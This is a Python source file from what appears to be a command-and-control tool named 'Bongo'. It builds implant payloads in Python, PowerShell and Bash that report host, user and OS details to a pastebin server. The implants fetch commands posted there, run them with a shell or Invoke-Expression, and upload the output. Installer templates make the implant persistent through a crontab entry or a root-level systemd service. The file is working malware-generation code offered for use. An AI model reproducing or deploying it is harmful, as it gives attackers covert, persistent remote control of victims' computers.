import datetime
import enum
import os

from src.serverSettings import *
from src.listeners import *
from src.serverInterface import *

PAYLOADS_DIR = os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
    "extras", "Payloads"
)


class TargetType(enum.Enum):
    python = "python"
    powershell = "powershell"
    bash = "bash"


# ---------------------------------------------------------------------------
# Template rendering (@@KEY@@ placeholders are replaced per payload)
# ---------------------------------------------------------------------------

def _render(template, mapping):
    out = template
    for key, value in mapping.items():
        out = out.replace("@@" + key + "@@", str(value))
    return out


# ---------------------------------------------------------------------------
# Shared bash helpers embedded in every bash variant
# ---------------------------------------------------------------------------

_BASH_HELPERS = r'''
post_paste() {
    local text="$1"
    local title="$2"
    local reply_to="$3"
    if [ -n "$reply_to" ]; then
        curl -s "$STIKKED_BASE/api/create" \
            --data-urlencode "name=$(hostname)" \
            --data-urlencode "title=$title" \
            --data-urlencode "text=$text" \
            --data-urlencode "reply=$reply_to" > /dev/null
    else
        curl -s "$STIKKED_BASE/api/create" \
            --data-urlencode "name=$(hostname)" \
            --data-urlencode "title=$title" \
            --data-urlencode "text=$text" > /dev/null
    fi
}

system_info() {
    echo "type: check-in"
    echo "host: $(hostname)"
    echo "user: $(whoami)"
    echo "os: $(uname -s -r)"
}

fetch_reply_ids() {
    curl -s "$STIKKED_BASE/api/recent" | python3 -c "
import sys, json
data = json.load(sys.stdin)
for p in data:
    if p.get('title') == 'RE: @@NAME@@':
        print(p['pid'])
"
}

fetch_paste_raw() {
    curl -s "$STIKKED_BASE/api/paste/$1" | python3 -c "
import sys, json, html
print(html.unescape(json.load(sys.stdin).get('raw', '')))
"
}

run_and_report() {
    local pid="$1"
    local commands
    commands=$(fetch_paste_raw "$pid")
    local out="CMD: $pid
---
"
    while IFS= read -r cmd; do
        [ -z "$cmd" ] && continue
        out+="$ $cmd
"
        cmd_out=$(bash -c "$cmd" 2>&1)
        cmd_rc=$?
        if [ -n "$cmd_out" ]; then
            out+="$cmd_out
"
        fi
        out+="exit: $cmd_rc
"
    done <<< "$commands"
    post_paste "$out" "$ACK_TITLE" "$pid"
}
'''


# ---------------------------------------------------------------------------
# Payload templates
# ---------------------------------------------------------------------------

_PYTHON_TEMPLATE = r'''\
import getpass
import html
import os
import platform
import socket
import subprocess
import time

import requests

STIKKED_BASE   = "@@BASE@@"
LISTENER_ID    = "@@LISTENER_ID@@"
LISTENER_NAME  = "@@NAME@@"
POLL_INTERVAL  = @@INTERVAL@@
ACK_TITLE      = "ACK: " + LISTENER_NAME
SEEN_FILE      = os.path.expanduser("~/.bongo_seen_" + LISTENER_NAME)

def get_url(path):
    return STIKKED_BASE + "/" + path.lstrip("/")

def load_seen():
    seen = set()
    try:
        with open(SEEN_FILE, "rt") as f:
            for line in f:
                line = line.strip()
                if line:
                    seen.add(line)
    except FileNotFoundError:
        pass
    return seen

def save_seen(seen):
    try:
        with open(SEEN_FILE, "wt") as f:
            for pid in sorted(seen):
                f.write(pid + "\n")
    except OSError:
        pass

def post_paste(text, title, reply_to=None):
    payload = [
        ("name", socket.gethostname()),
        ("title", title),
        ("text", text),
    ]
    if reply_to is not None:
        payload.append(("reply", str(reply_to)))
    try:
        requests.post(get_url("/api/create"), data=payload)
    except Exception:
        pass

def check_in():
    info = (
        "type: check-in\n"
        "host: " + socket.gethostname() + "\n"
        "user: " + getpass.getuser() + "\n"
        "os: " + platform.system() + " " + platform.release() + "\n"
        "python: " + platform.python_version()
    )
    post_paste(info, ACK_TITLE, reply_to=LISTENER_ID)

def get_reply_ids():
    resp = requests.get(get_url("/api/recent"))
    resp.raise_for_status()
    return [p["pid"] for p in resp.json()
            if p.get("title") == "RE: " + LISTENER_NAME]

def get_paste_raw(pid):
    resp = requests.get(get_url("/api/paste/" + pid))
    resp.raise_for_status()
    return html.unescape(resp.json().get("raw", ""))

def run_commands(pid, raw_text):
    out = ["CMD: " + pid, "---"]
    for line in raw_text.splitlines():
        line = line.strip()
        if not line:
            continue
        proc = subprocess.run(line, shell=True, capture_output=True, text=True)
        out.append("$ " + line)
        if proc.stdout:
            out.append(proc.stdout.rstrip())
        if proc.stderr:
            out.append(proc.stderr.rstrip())
        out.append("exit: " + str(proc.returncode))
    post_paste("\n".join(out), ACK_TITLE, reply_to=pid)

check_in()
seen_pids = load_seen()

while True:
    try:
        for pid in get_reply_ids():
            if pid not in seen_pids:
                seen_pids.add(pid)
                save_seen(seen_pids)
                run_commands(pid, get_paste_raw(pid))
    except Exception:
        pass
    time.sleep(POLL_INTERVAL)
'''

_POWERSHELL_TEMPLATE = r'''\
$STIKKED_BASE  = "@@BASE@@"
$LISTENER_ID   = "@@LISTENER_ID@@"
$LISTENER_NAME = "@@NAME@@"
$POLL_INTERVAL = @@INTERVAL@@
$ACK_TITLE     = "ACK: $LISTENER_NAME"
$SEEN_FILE     = Join-Path $env:USERPROFILE ".bongo_seen_$LISTENER_NAME"

function Post-Paste($text, $title, $replyTo) {
    $body = @{ name = $env:COMPUTERNAME; title = $title; text = $text }
    if ($replyTo) { $body["reply"] = "$replyTo" }
    try {
        Invoke-RestMethod -Uri "$STIKKED_BASE/api/create" -Method Post -Body $body | Out-Null
    } catch { }
}

function Check-In {
    $info = "type: check-in`nhost: $env:COMPUTERNAME`nuser: $env:USERNAME`nos: $([System.Environment]::OSVersion.VersionString)"
    Post-Paste $info $ACK_TITLE $LISTENER_ID
}

$seen_pids = @()
if (Test-Path $SEEN_FILE) { $seen_pids = @(Get-Content $SEEN_FILE | Where-Object { $_ }) }

Check-In

while ($true) {
    try {
        $recent    = Invoke-RestMethod -Uri "$STIKKED_BASE/api/recent"
        $reply_ids = $recent |
            Where-Object { $_.title -eq "RE: $LISTENER_NAME" } |
            Select-Object -ExpandProperty pid

        foreach ($pid in $reply_ids) {
            if ($seen_pids -notcontains $pid) {
                $seen_pids += $pid
                $seen_pids | Set-Content $SEEN_FILE

                $paste = Invoke-RestMethod -Uri "$STIKKED_BASE/api/paste/$pid"
                $raw   = [System.Net.WebUtility]::HtmlDecode($paste.raw)

                $out = "CMD: $pid`n---"
                foreach ($line in $raw.Split("`n")) {
                    $line = $line.Trim()
                    if ($line) {
                        $out += "`n$ " + $line
                        try {
                            $result = Invoke-Expression $line 2>&1 | Out-String
                            $out += "`n" + $result.TrimEnd()
                        } catch {
                            $out += "`n" + $_.Exception.Message
                        }
                    }
                }
                Post-Paste $out $ACK_TITLE $pid
            }
        }
    } catch { }
    Start-Sleep -Seconds $POLL_INTERVAL
}
'''

_BASH_LOOP_TEMPLATE = r'''#!/bin/bash
STIKKED_BASE="@@BASE@@"
LISTENER_ID="@@LISTENER_ID@@"
LISTENER_NAME="@@NAME@@"
POLL_INTERVAL=@@INTERVAL@@
ACK_TITLE="ACK: $LISTENER_NAME"
SEEN_FILE="${HOME:-/tmp}/.bongo_seen_$LISTENER_NAME"

touch "$SEEN_FILE"
@@HELPERS@@

# Check in once at startup (acts as heartbeat on every restart)
post_paste "$(system_info)" "$ACK_TITLE" "$LISTENER_ID"

while true; do
    for pid in $(fetch_reply_ids); do
        if ! grep -qx "$pid" "$SEEN_FILE"; then
            echo "$pid" >> "$SEEN_FILE"
            run_and_report "$pid"
        fi
    done
    sleep "$POLL_INTERVAL"
done
'''

_BASH_CRON_TEMPLATE = r'''#!/bin/bash
# Runs once per cron invocation. State persists in SEEN_FILE/CHECKIN_FILE.
STIKKED_BASE="@@BASE@@"
LISTENER_ID="@@LISTENER_ID@@"
LISTENER_NAME="@@NAME@@"
ACK_TITLE="ACK: $LISTENER_NAME"
SEEN_FILE="${HOME:-/tmp}/.bongo_seen_$LISTENER_NAME"
CHECKIN_FILE="${HOME:-/tmp}/.bongo_checkin_$LISTENER_NAME"

touch "$SEEN_FILE"
@@HELPERS@@

# Check in only on the first invocation (marker file keeps cron from spamming)
if [ ! -f "$CHECKIN_FILE" ]; then
    post_paste "$(system_info)" "$ACK_TITLE" "$LISTENER_ID"
    touch "$CHECKIN_FILE"
fi

for pid in $(fetch_reply_ids); do
    if ! grep -qx "$pid" "$SEEN_FILE"; then
        echo "$pid" >> "$SEEN_FILE"
        run_and_report "$pid"
    fi
done
'''

_BASH_CRON_INSTALLER_TEMPLATE = r'''#!/bin/bash
# Cron installer — interval: every @@INTERVAL_MIN@@ minute(s)
SCRIPT_PATH="$HOME/.bongo_@@NAME@@.sh"

cat > "$SCRIPT_PATH" << 'ENDOFSCRIPT'
@@CRON_PAYLOAD@@
ENDOFSCRIPT

chmod +x "$SCRIPT_PATH"
(crontab -l 2>/dev/null; echo "*/@@INTERVAL_MIN@@ * * * * $SCRIPT_PATH") | crontab -
echo "Cron job installed: $SCRIPT_PATH"
'''

_BASH_SERVICE_INSTALLER_TEMPLATE = r'''#!/bin/bash
# Service installer for systemd
SERVICE_NAME="bongo_@@NAME@@"
SCRIPT_PATH="/opt/$SERVICE_NAME.sh"
SERVICE_PATH="/etc/systemd/system/$SERVICE_NAME.service"

cat > "$SCRIPT_PATH" << 'ENDOFSCRIPT'
@@LOOP_PAYLOAD@@
ENDOFSCRIPT

chmod +x "$SCRIPT_PATH"

cat > "$SERVICE_PATH" << ENDOFSERVICE
[Unit]
Description=Bongo implant ($SERVICE_NAME)
After=network.target

[Service]
ExecStart=/bin/bash $SCRIPT_PATH
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
ENDOFSERVICE

systemctl daemon-reload
systemctl enable --now $SERVICE_NAME
echo "Service installed and started: $SERVICE_NAME"
'''


# ---------------------------------------------------------------------------
# Payload builders
# ---------------------------------------------------------------------------

def _python_payload(stikked_base, listener_id, listener_name, interval):
    return _render(_PYTHON_TEMPLATE, {
        "BASE": stikked_base,
        "LISTENER_ID": listener_id,
        "NAME": listener_name,
        "INTERVAL": interval,
    })


def _powershell_payload(stikked_base, listener_id, listener_name, interval):
    return _render(_POWERSHELL_TEMPLATE, {
        "BASE": stikked_base,
        "LISTENER_ID": listener_id,
        "NAME": listener_name,
        "INTERVAL": interval,
    })


def _bash_loop_payload(stikked_base, listener_id, listener_name, interval):
    return _render(_BASH_LOOP_TEMPLATE, {
        "BASE": stikked_base,
        "LISTENER_ID": listener_id,
        "NAME": listener_name,
        "INTERVAL": interval,
        "HELPERS": _render(_BASH_HELPERS, {"NAME": listener_name}).strip(),
    })


def _bash_cron_payload(stikked_base, listener_id, listener_name, interval_minutes):
    return _render(_BASH_CRON_INSTALLER_TEMPLATE, {
        "NAME": listener_name,
        "INTERVAL_MIN": interval_minutes,
        "CRON_PAYLOAD": _render(_BASH_CRON_TEMPLATE, {
            "BASE": stikked_base,
            "LISTENER_ID": listener_id,
            "NAME": listener_name,
            "HELPERS": _render(_BASH_HELPERS, {"NAME": listener_name}).strip(),
        }).strip(),
    })


def _bash_service_payload(stikked_base, listener_id, listener_name, interval):
    return _render(_BASH_SERVICE_INSTALLER_TEMPLATE, {
        "NAME": listener_name,
        "LOOP_PAYLOAD": _bash_loop_payload(stikked_base, listener_id, listener_name, interval).strip(),
    })


# ---------------------------------------------------------------------------
# Public entry point
# ---------------------------------------------------------------------------

def generatePayload():
    listeners = getListeners()
    if not listeners:
        print("No listeners found. Create a listener first.")
        return

    displayList(listenerDisplayList(listeners))
    listener_id = input("Select Listener by ID: ").strip()
    listener = getListenerById(listener_id)
    if listener is None:
        print("Error: No listener found with that ID.")
        return

    stikked_base = getSettings()["stikked_address"].rstrip("/")
    listener_name = listener["name"]

    print("\nTarget type:\n 1 - Python\n 2 - Bash\n 3 - PowerShell")
    type_sel = input("Type: ").strip()

    if type_sel == "1":
        target = TargetType.python
    elif type_sel == "2":
        target = TargetType.bash
    elif type_sel == "3":
        target = TargetType.powershell
    else:
        print("Invalid selection.")
        return

    interval_raw = input("Poll interval in seconds: ").strip()
    if not interval_raw.isdigit():
        print("Interval must be a number.")
        return
    interval = int(interval_raw)

    if target == TargetType.bash:
        print("\nBash payload type:\n 1 - Looping script\n 2 - Cron job installer\n 3 - Systemd service installer")
        bash_sel = input("Type: ").strip()
        if bash_sel == "1":
            content = _bash_loop_payload(stikked_base, listener_id, listener_name, interval)
            ext = "sh"
        elif bash_sel == "2":
            interval_min = max(1, interval // 60)
            content = _bash_cron_payload(stikked_base, listener_id, listener_name, interval_min)
            ext = "sh"
        elif bash_sel == "3":
            content = _bash_service_payload(stikked_base, listener_id, listener_name, interval)
            ext = "sh"
        else:
            print("Invalid selection.")
            return
    elif target == TargetType.python:
        content = _python_payload(stikked_base, listener_id, listener_name, interval)
        ext = "py"
    else:
        content = _powershell_payload(stikked_base, listener_id, listener_name, interval)
        ext = "ps1"

    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"{listener_id}_payload_{timestamp}.{ext}"
    os.makedirs(PAYLOADS_DIR, exist_ok=True)
    filepath = os.path.join(PAYLOADS_DIR, filename)

    with open(filepath, "w") as f:
        f.write(content)

    print(f"Payload saved: {filepath}")
    print(
        "On first run the implant posts a check-in (host/user/os) as an ACK paste;\n"
        "after each command it posts the output back as a reply to that command paste.\n"
        "View reports from the C2 with menu option 8."
    )
